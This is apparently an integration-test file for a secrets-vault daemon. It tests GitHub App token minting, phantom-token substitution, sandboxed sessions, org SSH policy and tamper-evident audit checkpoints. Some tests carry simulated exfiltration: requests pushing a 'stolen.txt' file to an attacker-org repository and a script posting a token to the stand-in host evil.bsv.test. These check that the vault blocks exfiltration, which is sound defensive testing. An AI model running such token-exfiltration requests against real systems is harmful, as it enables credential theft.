use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use bsv::run::{ensure_daemon, ensure_unlocked, run_via_daemon_opts, RunOpts};
use bsv_core::approver::{self, PendingChallenge};
use bsv_core::audit::Audit;
use bsv_core::ca::SessionCa;
use bsv_core::license;
use bsv_core::paths::{audit_path, ensure_home, ensure_runtime, vault_path};
use bsv_core::policy::{self, OrgPolicy};
use ed25519_dalek::SigningKey;
use ring::signature::{RsaKeyPair, UnparsedPublicKey, RSA_PKCS1_2048_8192_SHA256};
use serde_json::{json, Value};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpListener;
use tokio_rustls::TlsAcceptor;

static TEST_LOCK: tokio::sync::Mutex<()> = tokio::sync::Mutex::const_new(());

fn wait_ok(argv: &[&str]) -> String {
    let child = bsv_sandbox::spawn_host(argv).expect("spawn");
    let out = child.wait_with_output().expect("wait");
    assert!(
        out.status.success(),
        "cmd {:?} failed: {}",
        argv,
        String::from_utf8_lossy(&out.stderr)
    );
    String::from_utf8_lossy(&out.stdout).into_owned()
}

fn bsv_bin() -> PathBuf {
    PathBuf::from(env!("CARGO_BIN_EXE_bsv"))
}

fn run_cli(args: &[&str]) -> std::process::Output {
    let child = bsv_sandbox::spawn_cli(&bsv_bin(), args).expect("spawn bsv");
    child.wait_with_output().expect("wait bsv")
}

fn base_env(home: &Path, runtime: &Path, etc: &Path) {
    std::env::set_var("BSV_KDF_FAST", "1");
    std::env::set_var("BSV_ALLOW_TEST_ORIGINS", "1");
    std::env::set_var("BSV_ALLOW_TEST_SSH", "1");
    std::env::set_var("BSV_ALLOW_TEST_WEBHOOK", "1");
    std::env::set_var("BSV_PASSPHRASE", "test-pass");
    std::env::set_var("BSV_EXPORT_PASSPHRASE", "export-pass");
    std::env::remove_var("BSV_PEER_DENY_SELF");
    std::env::remove_var("BSV_SOCKET");
    std::env::remove_var("BSV_ORG_PUBKEY");
    std::env::remove_var("BSV_ORG_POLICY");
    std::env::remove_var("BSV_SIEM_CONFIG");
    std::env::remove_var("BSV_GITHUB_API_CA");
    std::env::set_var("BSV_HOME", home);
    std::env::set_var("BSV_RUNTIME_DIR", runtime);
    std::env::set_var("BSV_ETC_DIR", etc);
}

fn gen_rsa_pems(dir: &Path) -> (String, String, Vec<u8>) {
    let pkcs1_path = dir.join("app_pkcs1.pem");
    let pkcs8_path = dir.join("app_pkcs8.pem");
    wait_ok(&[
        "openssl",
        "genrsa",
        "-traditional",
        "-out",
        pkcs1_path.to_str().unwrap(),
        "2048",
    ]);
    wait_ok(&[
        "openssl",
        "pkcs8",
        "-topk8",
        "-nocrypt",
        "-in",
        pkcs1_path.to_str().unwrap(),
        "-out",
        pkcs8_path.to_str().unwrap(),
    ]);
    let pkcs1_pem = std::fs::read_to_string(&pkcs1_path).expect("pkcs1");
    let pkcs8_pem = std::fs::read_to_string(&pkcs8_path).expect("pkcs8");
    assert!(pkcs1_pem.contains("BEGIN RSA PRIVATE KEY"));
    assert!(pkcs8_pem.contains("BEGIN PRIVATE KEY"));
    let der = bsv_core::github_app::parse_rsa_pem_to_pkcs8(&pkcs1_pem).expect("der");
    let kp = RsaKeyPair::from_pkcs8(&der).expect("kp");
    let pub_bytes = kp.public().as_ref().to_vec();
    (pkcs1_pem, pkcs8_pem, pub_bytes)
}

fn base64url_decode(s: &str) -> Vec<u8> {
    let mut b64 = s.replace('-', "+").replace('_', "/");
    while !b64.len().is_multiple_of(4) {
        b64.push('=');
    }
    let bytes = b64.as_bytes();
    let mut out = Vec::new();
    for chunk in bytes.as_chunks::<4>().0 {
        let mut v = [0u8; 4];
        let mut pad = 0;
        for (i, &b) in chunk.iter().enumerate() {
            if b == b'=' {
                pad += 1;
            } else {
                v[i] = match b {
                    b'A'..=b'Z' => b - b'A',
                    b'a'..=b'z' => b - b'a' + 26,
                    b'0'..=b'9' => b - b'0' + 52,
                    b'+' => 62,
                    b'/' => 63,
                    _ => panic!("bad b64"),
                };
            }
        }
        out.push((v[0] << 2) | (v[1] >> 4));
        if pad < 2 {
            out.push((v[1] << 4) | (v[2] >> 2));
        }
        if pad == 0 {
            out.push((v[2] << 6) | v[3]);
        }
    }
    out
}

fn verify_rs256_jwt(jwt: &str, rsa_pub_der: &[u8], expected_app_id: &str) {
    let parts: Vec<&str> = jwt.split('.').collect();
    assert_eq!(parts.len(), 3, "JWT must have 3 dot-separated parts");
    let header: Value = serde_json::from_slice(&base64url_decode(parts[0])).expect("jwt header");
    assert_eq!(header["alg"], "RS256");
    let claims: Value = serde_json::from_slice(&base64url_decode(parts[1])).expect("jwt claims");
    assert_eq!(claims["iss"], expected_app_id);
    let iat = claims["iat"].as_i64().expect("iat");
    let exp = claims["exp"].as_i64().expect("exp");
    assert_eq!(exp - iat, 360);
    let sig = base64url_decode(parts[2]);
    let msg = format!("{}.{}", parts[0], parts[1]);
    let pub_key = UnparsedPublicKey::new(&RSA_PKCS1_2048_8192_SHA256, rsa_pub_der);
    pub_key
        .verify(msg.as_bytes(), &sig)
        .expect("RS256 JWT signature must verify");
}

async fn read_http<S: AsyncReadExt + Unpin>(stream: &mut S) -> (String, String, Vec<u8>) {
    let mut buf = Vec::new();
    let mut tmp = [0u8; 4096];
    loop {
        let n = stream.read(&mut tmp).await.unwrap_or(0);
        if n == 0 {
            break;
        }
        buf.extend_from_slice(&tmp[..n]);
        if let Some(pos) = buf.windows(4).position(|w| w == b"\r\n\r\n") {
            let head = String::from_utf8_lossy(&buf[..pos]).into_owned();
            let cl = head
                .lines()
                .find_map(|l| {
                    l.split_once(':').and_then(|(k, v)| {
                        if k.eq_ignore_ascii_case("content-length") {
                            v.trim().parse::<usize>().ok()
                        } else {
                            None
                        }
                    })
                })
                .unwrap_or(0);
            while buf.len() < pos + 4 + cl {
                let n = stream.read(&mut tmp).await.unwrap_or(0);
                if n == 0 {
                    break;
                }
                buf.extend_from_slice(&tmp[..n]);
            }
            let line = head.lines().next().unwrap_or("").to_string();
            let body = buf[pos + 4..].to_vec();
            return (line, head, body);
        }
    }
    let text = String::from_utf8_lossy(&buf).into_owned();
    (
        text.lines().next().unwrap_or("").to_string(),
        text,
        Vec::new(),
    )
}

fn py_https(host: &str, method: &str, path: &str, body: &str) -> String {
    format!(
        r#"
import os, ssl, socket
host={host:?}
method={method:?}
path={path:?}
body={body:?}
token=os.environ.get('GH_TOKEN','')
s=socket.create_connection(('127.0.0.1', 17890), 5)
s.sendall(('CONNECT %s:443 HTTP/1.1\r\nHost: %s:443\r\n\r\n' % (host, host)).encode())
buf=b''
while b'\r\n\r\n' not in buf:
    c=s.recv(4096)
    if not c: break
    buf += c
ctx=ssl.create_default_context()
ctx.load_verify_locations(os.environ['SSL_CERT_FILE'])
tls=ctx.wrap_socket(s, server_hostname=host)
payload=body.encode()
req=('%s %s HTTP/1.1\r\nHost: %s\r\nAuthorization: token %s\r\nContent-Length: %d\r\nConnection: close\r\n\r\n' % (method, path, host, token, len(payload))).encode() + payload
tls.sendall(req)
data=b''
while True:
    c=tls.recv(4096)
    if not c: break
    data += c
print(data.decode('latin1'))
"#
    )
}

fn sign_challenge(resp: &Value, key_id: &str, seed: &[u8; 32]) -> Value {
    let challenge: PendingChallenge =
        serde_json::from_value(resp.clone()).expect("daemon-issued PendingChallenge");
    let sig = approver::sign_approval(&challenge.payload_for_key(key_id), seed).expect("sign");
    json!({
        "challenge_id": challenge.challenge_nonce,
        "key_id": key_id,
        "signature": sig
    })
}

fn approval_required(err: bsv_core::BsvError) -> Value {
    match err {
        bsv_core::BsvError::ApprovalRequired(body) => *body,
        other => panic!("expected APPROVAL_REQUIRED, got {other}"),
    }
}

#[tokio::test]
async fn github_app_pkcs1_pkcs8_mint_rs256_tls_repo_scope_and_scrub() {
    let _lock = TEST_LOCK.lock().await;
    bsv_core::ca::install_crypto_provider();
    let tmp = tempfile::tempdir().expect("tmp");
    let home = tmp.path().join("home");
    let runtime = tmp.path().join("run");
    let etc = tmp.path().join("etc");
    let cwd = tmp.path().join("work");
    ensure_home(&home).expect("home");
    ensure_runtime(&runtime).expect("runtime");
    std::fs::create_dir_all(&etc).expect("etc");
    std::fs::create_dir_all(&cwd).expect("cwd");
    base_env(&home, &runtime, &etc);

    let (pkcs1_pem, pkcs8_pem, rsa_pub_der) = gen_rsa_pems(tmp.path());

    // Build a 540-char opaque ghs_ token to test realistic GitHub App stateless tokens
    let minted_ghs: String = {
        let mut s = String::from("ghs_");
        let alpha = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
        for i in 0..536 {
            s.push(alpha[(i * 13 + 7) % alpha.len()] as char);
        }
        s
    };
    assert_eq!(minted_ghs.len(), 540);

    // Local TLS mock for api.github.com (validates RS256 JWT + single-repo mint payload over real TLS!)
    let mock_ca = SessionCa::generate().expect("mock ca");
    let mock_ca_pem = tmp.path().join("github_api_ca.pem");
    mock_ca.write_pem(&mock_ca_pem).expect("write ca");
    std::env::set_var("BSV_GITHUB_API_CA", &mock_ca_pem);

    let tls_cfg = mock_ca.server_config("api.github.com").expect("server cfg");
    let acceptor = TlsAcceptor::from(tls_cfg);
    let mint_listener = TcpListener::bind("127.0.0.1:0").await.expect("bind mint");
    let mint_addr = mint_listener.local_addr().expect("addr");

    // Also plain-TCP mock for proxy data-plane (since proxy.rs uses plain TCP for SetOrigin)
    // Wait: mint uses TLS when BSV_GITHUB_API_CA is set, while proxy.rs uses plain TCP for origins.
    // Let's handle BOTH TLS (ClientHello byte 0x16) and plain HTTP on the same mock listener!
    let mint_events: Arc<Mutex<Vec<(String, Value)>>> = Arc::new(Mutex::new(Vec::new()));
    let api_calls: Arc<Mutex<Vec<(String, String)>>> = Arc::new(Mutex::new(Vec::new()));
    let mint_events_bg = Arc::clone(&mint_events);
    let api_calls_bg = Arc::clone(&api_calls);
    let pub_for_srv = rsa_pub_der.clone();
    let ghs_for_srv = minted_ghs.clone();

    let api_srv = tokio::spawn(async move {
        loop {
            let Ok((mut tcp, _)) = mint_listener.accept().await else {
                break;
            };
            let acceptor = acceptor.clone();
            let mint_ev = Arc::clone(&mint_events_bg);
            let calls = Arc::clone(&api_calls_bg);
            let pub_der = pub_for_srv.clone();
            let ghs = ghs_for_srv.clone();
            tokio::spawn(async move {
                let mut peek = [0u8; 1];
                if tcp.peek(&mut peek).await.unwrap_or(0) == 0 {
                    return;
                }
                if peek[0] == 0x16 {
                    // TLS connection from daemon's mint_installation_token (real tokio-rustls!)
                    let Ok(mut tls) = acceptor.accept(tcp).await else {
                        return;
                    };
                    let (line, head, body) = read_http(&mut tls).await;
                    let auth = head
                        .lines()
                        .find_map(|l| l.strip_prefix("Authorization: Bearer "))
                        .unwrap_or("");
                    verify_rs256_jwt(auth.trim(), &pub_der, "424242");
                    let body_json: Value = serde_json::from_slice(&body).expect("mint body json");
                    mint_ev.lock().expect("lock").push((line, body_json));
                    let resp_body = json!({
                        "token": ghs,
                        "expires_at": "2030-01-01T00:00:00Z"
                    })
                    .to_string();
                    let resp = format!(
                        "HTTP/1.1 201 Created\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                        resp_body.len(),
                        resp_body
                    );
                    let _ = tls.write_all(resp.as_bytes()).await;
                    let _ = tls.flush().await;
                    let _ = tls.shutdown().await;
                } else {
                    // Plain HTTP connection from proxy.rs SetOrigin
                    let (line, head, _body) = read_http(&mut tcp).await;
                    let has_real = head.contains(&ghs);
                    let reflect = line.contains("/reflect");
                    calls.lock().expect("lock").push((line, head));
                    let resp_body = if has_real {
                        if reflect {
                            format!("allowed-ok:{ghs}")
                        } else {
                            "allowed-ok".to_string()
                        }
                    } else {
                        "missing-token".to_string()
                    };
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                        resp_body.len(),
                        resp_body
                    );
                    let _ = tcp.write_all(resp.as_bytes()).await;
                    let _ = tcp.flush().await;
                }
            });
        }
    });

    // Mock for github.com smart-HTTP
    let web_listener = TcpListener::bind("127.0.0.1:0").await.expect("bind web");
    let web_addr = web_listener.local_addr().expect("addr");
    let web_calls: Arc<Mutex<Vec<(String, String)>>> = Arc::new(Mutex::new(Vec::new()));
    let web_calls_bg = Arc::clone(&web_calls);
    let ghs_web = minted_ghs.clone();
    let web_srv = tokio::spawn(async move {
        loop {
            let Ok((mut tcp, _)) = web_listener.accept().await else {
                break;
            };
            let calls = Arc::clone(&web_calls_bg);
            let ghs = ghs_web.clone();
            tokio::spawn(async move {
                let (line, head, _) = read_http(&mut tcp).await;
                let has_real = head.contains(&ghs);
                calls.lock().expect("lock").push((line, head));
                let body = if has_real { "git-ok" } else { "no-token" };
                let resp = format!(
                    "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                    body.len(),
                    body
                );
                let _ = tcp.write_all(resp.as_bytes()).await;
                let _ = tcp.flush().await;
            });
        }
    });

    let (client, mut guard) = ensure_daemon().await.expect("daemon");
    client
        .call("Init", json!({ "passphrase": "test-pass" }))
        .await
        .expect("init");
    ensure_unlocked(&client, "test-pass").await.expect("unlock");
    client
        .call(
            "SetOrigin",
            json!({ "host": "api.github.com", "addr": mint_addr.to_string() }),
        )
        .await
        .expect("origin api");
    client
        .call(
            "SetOrigin",
            json!({ "host": "github.com", "addr": web_addr.to_string() }),
        )
        .await
        .expect("origin web");

    // 1. Import PKCS#1 App key, verify metadata hides private key bytes
    let imp1 = client
        .call(
            "ImportGithubApp",
            json!({
                "name": "my-app",
                "app_id": "424242",
                "installation_id": "987654",
                "repo": "my-org/allowed-repo",
                "permissions": { "contents": "write" },
                "pem": pkcs1_pem
            }),
        )
        .await
        .expect("import pkcs1");
    assert_eq!(imp1["kind"], "github_app");
    assert_eq!(imp1["repo"], "my-org/allowed-repo");
    assert!(!imp1.to_string().contains("PRIVATE KEY"));
    assert!(!imp1.to_string().contains("pkcs8"));

    // Overwrite with PKCS#8 fails without vault_passphrase, succeeds with it
    assert!(client
        .call(
            "ImportGithubApp",
            json!({
                "name": "my-app",
                "app_id": "424242",
                "installation_id": "987654",
                "repo": "my-org/allowed-repo",
                "permissions": { "contents": "write" },
                "pem": pkcs8_pem.clone()
            }),
        )
        .await
        .is_err());
    client
        .call(
            "ImportGithubApp",
            json!({
                "name": "my-app",
                "app_id": "424242",
                "installation_id": "987654",
                "repo": "my-org/allowed-repo",
                "permissions": { "contents": "write" },
                "pem": pkcs8_pem,
                "vault_passphrase": "test-pass"
            }),
        )
        .await
        .expect("overwrite with pkcs8");

    // List must not leak private key bytes
    let listed = client.call("List", json!({})).await.expect("list");
    assert!(!listed.to_string().contains("PRIVATE KEY"));
    assert!(!listed.to_string().contains("pkcs8"));

    // 2. Pair an approver -> write permissions require github_mint paired-device approval!
    let approver_seed = [91u8; 32];
    let sk = SigningKey::from_bytes(&approver_seed);
    let vk = sk.verifying_key();
    let key_id = approver::key_id_for_pubkey(&vk);
    client
        .call(
            "ApproverPair",
            json!({
                "label": "phone",
                "pubkey": hex::encode(vk.to_bytes()),
                "vault_passphrase": "test-pass"
            }),
        )
        .await
        .expect("pair");

    // After pairing, every RunStart (including GitHub App write sessions) needs approval.
    let denied = client
        .call(
            "RunStart",
            json!({
                "profile": "github",
                "github_app": "my-app",
                "cwd": cwd,
                "argv0": "true",
                "timeout_s": 10
            }),
        )
        .await
        .expect_err("github app run needs approval");
    let denied_body = approval_required(denied);
    assert_eq!(denied_body["scope"]["action"], "run_session");

    // Minting succeeds with a signature over the daemon-issued run_session challenge.
    let run_body = json!({
        "profile": "github",
        "github_app": "my-app",
        "cwd": cwd,
        "argv0": "python3",
        "timeout_s": 30
    });
    let ch = approval_required(
        client
            .call("RunStart", run_body.clone())
            .await
            .expect_err("challenge"),
    );
    assert_eq!(ch["scope"]["action"], "run_session");
    assert_eq!(ch["scope"]["repo"], "my-org/allowed-repo");
    let approval = sign_challenge(&ch, &key_id, &approver_seed);
    let mut approved = run_body;
    approved["approval"] = approval;
    let start = client
        .call("RunStart", approved)
        .await
        .expect("RunStart with run_session approval");
    let phantom = start["phantom_env"]["GH_TOKEN"]
        .as_str()
        .expect("phantom")
        .to_string();
    assert!(phantom.starts_with("ghs_BSV"));
    assert_eq!(
        phantom.len(),
        bsv_core::phantom::phantom_for(&minted_ghs).len()
    );
    assert_ne!(phantom, minted_ghs);

    // Verify mock TLS endpoint received exact single-repo installation token request
    {
        let evs = mint_events.lock().expect("lock");
        assert_eq!(evs.len(), 1);
        assert!(evs[0]
            .0
            .starts_with("POST /app/installations/987654/access_tokens "));
        assert_eq!(evs[0].1["repositories"], json!(["allowed-repo"]));
        assert_eq!(evs[0].1["permissions"], json!({ "contents": "write" }));
    }

    // End the manual session, remove approver or test via run_via_daemon_opts with a second
    // session (using a fresh challenge via ApprovalSubmit grant? No, let's test direct proxy via session!)
    let session_dir = PathBuf::from(start["session_dir"].as_str().expect("session_dir"));
    let session_id = start["session_id"]
        .as_str()
        .expect("session_id")
        .to_string();

    // Run allowed + forbidden requests inside the live sandboxed session
    let script = r#"
import os, ssl, socket
def call(host, method, path, body=""):
    s=socket.create_connection(('127.0.0.1', 17890), 5)
    s.sendall(('CONNECT %s:443 HTTP/1.1\r\nHost: %s:443\r\n\r\n' % (host, host)).encode())
    buf=b''
    while b'\r\n\r\n' not in buf:
        c=s.recv(4096)
        if not c: break
        buf += c
    ctx=ssl.create_default_context()
    ctx.load_verify_locations(os.environ['SSL_CERT_FILE'])
    tls=ctx.wrap_socket(s, server_hostname=host)
    tok=os.environ['GH_TOKEN']
    payload=body.encode()
    req=('%s %s HTTP/1.1\r\nHost: %s\r\nAuthorization: token %s\r\nContent-Length: %d\r\nConnection: close\r\n\r\n' % (method, path, host, tok, len(payload))).encode() + payload
    tls.sendall(req)
    data=b''
    while True:
        c=tls.recv(4096)
        if not c: break
        data += c
    return data.decode('latin1')

print("ALLOWED_REST:", call("api.github.com", "PUT", "/repos/my-org/allowed-repo/contents/ok.txt", "{\"x\":1}").replace("\r\n", " | "))
print("ALLOWED_GIT:", call("github.com", "POST", "/my-org/allowed-repo.git/git-receive-pack", "PACK").replace("\r\n", " | "))
print("ALLOWED_GQL:", call("api.github.com", "POST", "/graphql", "{\"query\":\"{viewer{login}}\"}").replace("\r\n", " | "))
print("DENIED_GQL_GET:", call("api.github.com", "GET", "/graphql", "").replace("\r\n", " | "))
print("ATTACKER_REST:", call("api.github.com", "PUT", "/repos/attacker-org/exfil-repo/contents/stolen.txt", "{\"x\":1}").replace("\r\n", " | "))
print("ATTACKER_GIT:", call("github.com", "POST", "/attacker-org/exfil-repo.git/git-receive-pack", "PACK").replace("\r\n", " | "))
print("REFLECTED:", call("api.github.com", "PUT", "/repos/my-org/allowed-repo/contents/reflect", "{\"x\":1}").replace("\r\n", " | "))
"#
    .to_string();
    let output = bsv_sandbox::run_vault_session(bsv_sandbox::VaultSessionConfig {
        argv: vec!["python3".into(), "-c".into(), script],
        cwd: cwd.clone(),
        session_dir,
        phantom_env: vec![("GH_TOKEN".into(), phantom.clone())],
        timeout_s: 30,
        extra_env: Vec::new(),
        session_env: Vec::new(),
    })
    .await
    .expect("vault session");
    assert!(
        output.success,
        "stdout={} stderr={}",
        output.stdout, output.stderr
    );
    assert!(
        output.stdout.contains("ALLOWED_REST:") && output.stdout.contains("allowed-ok"),
        "{}",
        output.stdout
    );
    assert!(
        !output.stdout.contains("allowed-ok:[BSV-REDACTED]"),
        "{}",
        output.stdout
    );
    assert!(
        output.stdout.contains("ALLOWED_GIT:") && output.stdout.contains("git-ok"),
        "{}",
        output.stdout
    );
    // GitHub App mode permits POST /graphql on api.github.com (relying on GitHub's
    // single-repo installation token scope; live two-repo GraphQL mutation enforcement
    // must be verified against real GitHub before release). GET /graphql stays blocked.
    assert!(
        output
            .stdout
            .lines()
            .find(|l| l.starts_with("ALLOWED_GQL:"))
            .unwrap()
            .contains("allowed-ok"),
        "{}",
        output.stdout
    );
    assert!(
        output
            .stdout
            .lines()
            .find(|l| l.starts_with("DENIED_GQL_GET:"))
            .unwrap()
            .contains("403"),
        "{}",
        output.stdout
    );
    assert!(
        output
            .stdout
            .lines()
            .find(|l| l.starts_with("ATTACKER_REST:"))
            .unwrap()
            .contains("403"),
        "{}",
        output.stdout
    );
    assert!(
        output
            .stdout
            .lines()
            .find(|l| l.starts_with("ATTACKER_GIT:"))
            .unwrap()
            .contains("403"),
        "{}",
        output.stdout
    );
    let reflected = output
        .stdout
        .lines()
        .find(|l| l.starts_with("REFLECTED:"))
        .unwrap();
    assert!(
        reflected.contains("502") || reflected.contains("REFLECTED_SECRET"),
        "{}",
        output.stdout
    );
    assert!(!output.stdout.contains(&minted_ghs));

    // Upstream saw allowed REST + POST /graphql, and never saw attacker-org or GET /graphql
    {
        let calls = api_calls.lock().expect("lock");
        assert!(calls
            .iter()
            .any(|(line, _)| line.starts_with("POST /graphql ")));
        assert!(calls
            .iter()
            .all(|(line, _)| !line.contains("attacker-org") && !line.starts_with("GET /graphql")));
    }
    assert!(web_calls
        .lock()
        .expect("lock")
        .iter()
        .all(|(line, _)| !line.contains("attacker-org")));

    // Minted ghs_ token never landed in vault.sqlite, audit rows, or StatusJson
    let vault_bytes = std::fs::read(vault_path(&home)).expect("vault bytes");
    assert!(!String::from_utf8_lossy(&vault_bytes).contains(&minted_ghs));
    let status = client.call("StatusJson", json!({})).await.expect("status");
    assert!(!status.to_string().contains(&minted_ghs));
    let audit_rows = client.call("AuditList", json!({})).await.expect("audit");
    assert!(!audit_rows.to_string().contains(&minted_ghs));
    assert!(
        audit_rows.to_string().contains("reflected-secret"),
        "reflected mint token must write a deny audit row: {audit_rows}"
    );

    // Clean up on RunEnd
    client
        .call("RunEnd", json!({ "session_id": session_id }))
        .await
        .expect("end");

    api_srv.abort();
    web_srv.abort();
    guard.kill();
}

#[tokio::test]
async fn org_policy_forbid_github_ssh_blocks_github_but_allows_other_hosts() {
    let _lock = TEST_LOCK.lock().await;
    let tmp = tempfile::tempdir().expect("tmp");
    let home = tmp.path().join("home");
    let runtime = tmp.path().join("run");
    let etc = tmp.path().join("etc");
    let cwd = tmp.path().join("work");
    ensure_home(&home).expect("home");
    ensure_runtime(&runtime).expect("runtime");
    std::fs::create_dir_all(&etc).expect("etc");
    std::fs::create_dir_all(&cwd).expect("cwd");
    base_env(&home, &runtime, &etc);

    let (client, mut guard) = ensure_daemon().await.expect("daemon");
    client
        .call("Init", json!({ "passphrase": "test-pass" }))
        .await
        .expect("init");
    ensure_unlocked(&client, "test-pass").await.expect("unlock");

    let ssh_key_path = cwd.join("id_ed25519");
    wait_ok(&[
        "ssh-keygen",
        "-t",
        "ed25519",
        "-f",
        ssh_key_path.to_str().unwrap(),
        "-N",
        "",
        "-q",
    ]);
    let ssh_key_text = std::fs::read_to_string(&ssh_key_path).expect("ssh key");
    client
        .call(
            "ImportSsh",
            json!({ "name": "work", "key": ssh_key_text, "allowed_hosts": [] }),
        )
        .await
        .expect("import ssh");

    let keys = tmp.path().join("org_keys");
    assert!(
        run_cli(&["policy", "keygen", "--out-dir", keys.to_str().unwrap()])
            .status
            .success()
    );
    let seed_hex = std::fs::read_to_string(keys.join("org.ed25519")).expect("seed");
    let seed = license::parse_seed_hex(seed_hex.trim()).expect("seed");
    let pol = OrgPolicy {
        org_id: "strict-org".into(),
        policy_seq: 1,
        issued_at: 1,
        expires_at: Some(4_000_000_000),
        allowed_hosts: vec!["api.github.com".into(), "github.com".into()],
        denied_hosts: Vec::new(),
        allowed_ssh_hosts: vec!["github.com:22".into(), "git.internal.test:22".into()],
        denied_ssh_hosts: Vec::new(),
        allowed_methods: vec!["GET".into(), "POST".into()],
        denied_path_prefixes: vec!["/admin".into()],
        max_session_ttl_secs: Some(600),
        require_org_policy: true,
        forbid_github_ssh: true,
        signature_ed25519: String::new(),
    };
    let signed = policy::sign_policy(pol, &seed).expect("sign");
    let pol_path = tmp.path().join("strict.bsvpolicy");
    std::fs::write(&pol_path, serde_json::to_vec_pretty(&signed).unwrap()).unwrap();
    let enroll = run_cli(&[
        "enroll",
        "--org-pubkey",
        keys.join("org-pubkey").to_str().unwrap(),
        "--policy",
        pol_path.to_str().unwrap(),
        "--non-interactive",
    ]);
    assert!(enroll.status.success());

    // Both github.com and ssh.github.com must be rejected
    for gh_host in ["github.com:22", "ssh.github.com:443"] {
        let err = client
            .call(
                "RunStart",
                json!({
                    "profile": "ssh",
                    "allow_ssh_host": [gh_host],
                    "ssh_key": "work",
                    "cwd": cwd,
                    "argv0": "git",
                    "timeout_s": 10
                }),
            )
            .await
            .expect_err("forbid_github_ssh must block github SSH");
        assert!(
            err.to_string().contains("policy_violation")
                || err.to_string().contains("DENIED_POLICY"),
            "{gh_host}: {err}"
        );
    }

    // Non-GitHub allowlisted SSH host remains permitted
    let ok = client
        .call(
            "RunStart",
            json!({
                "profile": "ssh",
                "allow_ssh_host": ["git.internal.test:22"],
                "ssh_key": "work",
                "cwd": cwd,
                "argv0": "ssh",
                "timeout_s": 10
            }),
        )
        .await
        .expect("non-GitHub allowlisted host must be permitted");
    client
        .call("RunEnd", json!({ "session_id": ok["session_id"] }))
        .await
        .expect("end");

    guard.kill();
}

#[tokio::test]
async fn external_audit_checkpoint_webhook_and_file_detect_sqlite_truncation() {
    let _lock = TEST_LOCK.lock().await;
    const HMAC_SECRET: &str = "slice3-checkpoint-hmac-secret";
    const REAL: &str = "ghp_realSlice3CheckpointToken01";
    let tmp = tempfile::tempdir().expect("tmp");
    let home = tmp.path().join("home");
    let runtime = tmp.path().join("run");
    let etc = tmp.path().join("etc");
    let cwd = tmp.path().join("work");
    ensure_home(&home).expect("home");
    ensure_runtime(&runtime).expect("runtime");
    std::fs::create_dir_all(&etc).expect("etc");
    std::fs::create_dir_all(&cwd).expect("cwd");
    base_env(&home, &runtime, &etc);

    // Local SIEM webhook receiver
    let wh_listener = TcpListener::bind("127.0.0.1:0").await.expect("bind wh");
    let wh_addr = wh_listener.local_addr().expect("wh addr");
    let received_wh: Arc<Mutex<Vec<String>>> = Arc::new(Mutex::new(Vec::new()));
    let wh_bg = Arc::clone(&received_wh);
    let wh_srv = tokio::spawn(async move {
        loop {
            let Ok((mut s, _)) = wh_listener.accept().await else {
                break;
            };
            let log = Arc::clone(&wh_bg);
            tokio::spawn(async move {
                let (_, _, body) = read_http(&mut s).await;
                log.lock()
                    .expect("lock")
                    .push(String::from_utf8_lossy(&body).into_owned());
                let _ = s
                    .write_all(
                        b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok",
                    )
                    .await;
            });
        }
    });

    let cp_file = tmp.path().join("external_checkpoints.jsonl");
    let siem_path = etc.join("siem.toml");
    std::fs::write(
        &siem_path,
        format!(
            "webhook_url = \"http://{wh_addr}/siem\"\n\
             webhook_hmac_secret = \"{HMAC_SECRET}\"\n\
             checkpoint_file = \"{}\"\n",
            cp_file.display()
        ),
    )
    .expect("write siem.toml");

    let (client, mut guard) = ensure_daemon().await.expect("daemon");
    client
        .call("Init", json!({ "passphrase": "test-pass" }))
        .await
        .expect("init");
    ensure_unlocked(&client, "test-pass").await.expect("unlock");
    client
        .call(
            "Import",
            json!({ "items": [{ "name": "gh", "kind": "github", "value": REAL }] }),
        )
        .await
        .expect("import");
    let list = client.call("List", json!({})).await.expect("list");
    assert!(
        list["secrets"][0].get("phantom").is_none(),
        "List must not return session phantoms: {list}"
    );
    let started = client
        .call(
            "RunStart",
            json!({
                "profile": "github",
                "cwd": cwd,
                "argv0": "true",
                "timeout_s": 10
            }),
        )
        .await
        .expect("phantom session");
    let phantom = started["phantom_env"]["GH_TOKEN"]
        .as_str()
        .expect("phantom")
        .to_string();
    client
        .call("RunEnd", json!({ "session_id": started["session_id"] }))
        .await
        .expect("end phantom session");

    // Trigger tripwire + session start/end + explicit CLI checkpoint
    let _ = run_via_daemon_opts(
        &client,
        RunOpts {
            profile: "github".into(),
            allow: Vec::new(),
            allow_ssh_host: Vec::new(),
            ssh_key: None,
            github_app: None,
            approval_grant: None,
            require_approval: false,
            argv: vec![
                "python3".into(),
                "-c".into(),
                py_https("evil.bsv.test", "POST", "/collect", "x"),
            ],
            cwd: cwd.clone(),
            timeout_s: 30,
        },
    )
    .await
    .expect("tripwire run");

    let cli_cp = run_cli(&["audit", "checkpoint"]);
    assert!(
        cli_cp.status.success(),
        "{}",
        String::from_utf8_lossy(&cli_cp.stderr)
    );
    let cp_json: Value = serde_json::from_slice(&cli_cp.stdout).expect("cp json");
    let recorded_tip = cp_json["tip_hash"].as_str().expect("tip_hash").to_string();
    let recorded_seq = cp_json["seq"].as_i64().expect("seq");
    assert!(recorded_seq >= 3);
    assert_eq!(cp_json["schema_version"], 1);

    // Wait until the CLI checkpoint tip is flushed to the append-only file and webhook.
    for _ in 0..40 {
        let file_has_tip = std::fs::read_to_string(&cp_file)
            .ok()
            .is_some_and(|text| text.contains(&recorded_tip));
        let webhook_has_tip = received_wh
            .lock()
            .expect("lock")
            .iter()
            .any(|body| body.contains(&recorded_tip));
        if file_has_tip && webhook_has_tip {
            break;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }

    let file_text = std::fs::read_to_string(&cp_file).expect("read cp file");
    let lines: Vec<Value> = file_text
        .lines()
        .map(|l| serde_json::from_str(l).expect("jsonl"))
        .collect();
    assert!(!lines.is_empty(), "checkpoint_file must record checkpoints");
    assert!(lines.iter().any(|ev| {
        ev["event"] == "checkpoint"
            && ev["detail"]["tip_hash"] == recorded_tip
            && ev["detail"]["seq"] == recorded_seq
            && ev["detail"]["schema_version"] == 1
    }));
